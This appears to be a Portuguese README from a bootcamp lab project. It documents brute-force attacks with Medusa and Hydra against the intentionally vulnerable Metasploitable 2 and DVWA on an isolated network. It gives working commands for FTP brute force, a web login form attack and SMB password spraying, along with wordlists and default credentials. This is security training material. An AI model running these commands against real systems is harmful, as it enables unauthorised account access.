# desafio-brute-force-DIO

# Ataques de Força Bruta com Medusa, Hydra e Kali Linux

Projeto prático desenvolvido para o desafio da **DIO**, com foco em auditoria de
segurança usando **Kali Linux**, **Medusa** e **Hydra** contra ambientes
propositalmente vulneráveis (**Metasploitable 2** e **DVWA**). O objetivo é
simular ataques de força bruta em diferentes serviços e documentar a
execução.

---

## Objetivos

- Compreender ataques de força bruta em diferentes serviços (FTP, Web e SMB);
- Utilizar o Kali Linux com Medusa e Hydra para auditoria em ambiente controlado;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Documentar o processo técnico de forma clara.

---

## Ferramentas utilizadas

| Ferramenta        | Função                                             |
|-------------------|----------------------------------------------------|
| VirtualBox        | Virtualização das máquinas                         |
| Kali Linux        | Máquina atacante                                   |
| Metasploitable 2  | Alvo vulnerável (FTP e SMB)                         |
| DVWA              | Aplicação web vulnerável (formulário de login)     |
| Medusa            | Força bruta (FTP e SMB)                             |
| Hydra             | Força bruta em formulário web                       |
| Nmap              | Reconhecimento e enumeração de serviços            |
| enum4linux        | Enumeração de usuários SMB                          |

---

## 1. Configuração do ambiente

O laboratório foi montado com duas máquinas virtuais no VirtualBox, conectadas
por uma **rede host-only** (sem acesso à internet, apenas comunicação entre as
VMs):

1. Criação da rede host-only no VirtualBox (faixa `192.168.56.0/24`);
2. Configuração de ambas as VMs na Placa 1 como "Rede somente-anfitrião";
3. Teste de conectividade entre elas:

```bash
ping -c 3 192.168.56.102
```

| Máquina          | IP (exemplo)      | Credenciais padrão      |
|------------------|-------------------|-------------------------|
| Kali Linux       | `192.168.56.101`  | (definidas pelo usuário)|
| Metasploitable 2 | `192.168.56.102`  | `msfadmin` / `msfadmin` |

---

## 2. Reconhecimento (Nmap)

Antes dos ataques, foi feita uma varredura para identificar os serviços ativos:

```bash
nmap -sV -p- 192.168.56.102 -oN nmap_metasploitable.txt
```

Serviços relevantes identificados: **FTP (21)**, **SMB (139/445)** e
**HTTP (80)**.

---

## 3. Wordlists

Foram criadas listas simples para o laboratório.

**usuarios.txt**
```
admin
root
msfadmin
user
service
```

**senhas.txt**
```
123456
password
admin
msfadmin
root
senha123
Password123
```
---

## 4. Ataque 1 — Força bruta em FTP

```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas.txt -M ftp
```

Variação testando múltiplos usuários:
```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp -t 4
```

Validação do acesso obtido:
```bash
ftp 192.168.56.102
```

**Principais parâmetros do Medusa:**
`-h` alvo · `-u`/`-U` usuário ou arquivo · `-p`/`-P` senha ou arquivo · `-M` módulo · `-t` threads

---

## 5. Ataque 2 — Formulário web (DVWA)

A ferramenta utilizada foi o **Hydra**,
que se mostrou mais direta e confiável para formulários web:

```bash
hydra -l admin -P senhas.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

A senha válida identificada para o usuário `admin` foi **`password`**.

### Observação técnica

Inicialmente o ataque foi tentado com o módulo `web-form` do Medusa, que
retornou um **falso positivo** — indicava `123456` como senha correta apenas por
ser a primeira da lista. A causa estava na configuração do `DENY-SIGNAL` (o
texto que identifica a falha de login):

- Havia um **espaço** após os dois-pontos, fazendo o valor ser lido como vazio;
- O texto estava em **minúsculas** (`login failed`), enquanto o DVWA retorna
  `Login failed` com inicial maiúscula.

Como o Medusa diferencia maiúsculas de minúsculas, o sinal de falha não era
encontrado e a primeira tentativa era marcada como sucesso. Diante disso, o
ataque prosseguiu com o Hydra.

> Comando equivalente no Medusa:
> ```bash
> medusa -h 192.168.56.102 -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/login.php" -m FORM-DATA:"post?username=&password=&Login=Login" -m DENY-SIGNAL:"Login failed"
> ```

---

## 6. Ataque 3 — Password spraying em SMB

Enumeração dos usuários disponíveis:
```bash
enum4linux -U 192.168.56.102
```

Password spraying — uma senha comum testada contra vários usuários, reduzindo o
risco de bloqueio de conta em comparação ao brute force tradicional:
```bash
medusa -h 192.168.56.102 -U usuarios.txt -p "msfadmin" -M smbnt
```


